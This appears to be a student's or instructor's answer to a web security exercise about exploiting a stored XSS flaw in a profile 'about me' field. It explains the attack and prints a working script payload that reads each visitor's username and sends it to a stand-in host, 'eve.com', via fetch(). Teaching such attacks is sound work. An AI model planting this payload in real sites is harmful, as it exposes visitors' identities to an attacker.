# Answer to Question A: Privacy Violation

Eve can exploit the Cross-Site Scripting (XSS) vulnerability in the "about me" section of her profile to discover the usernames of users visiting her profile. Here's how she can do it:

1. **Exploiting XSS Vulnerability**: Eve injects malicious HTML and JavaScript code into her "about me" section. Since the website displays this content without proper sanitization, the code will be executed in the context of the visitor's browser.

2. **Fetching Username**: When a user visits Eve's profile, the injected JavaScript can access the DOM (Document Object Model) of the page. The username is displayed at the corner of the page, so the JavaScript can extract this information.

3. **Sending Username to Eve**: The JavaScript can then send the extracted username to Eve. This can be done using various methods such as making an HTTP request to a server controlled by Eve, or using web sockets to establish a real-time connection.

Here is a sample JavaScript code that Eve could use:

```html
<script>
  // Extract the username from the DOM
  const username = document.querySelector('.username').textContent;
  
  // Send the username to Eve's server
  fetch('https://eve.com/collect?username=' + encodeURIComponent(username))
    .then(response => response.text())
    .then(data => console.log(data))
    .catch(error => console.error('Error:', error));
</script>
```

In this code:
- The username is extracted from the DOM element with the class `username`.
- The username is then sent to Eve's server using the `fetch` API.

By using this method, Eve can collect the usernames of all users who visit her profile, violating their privacy.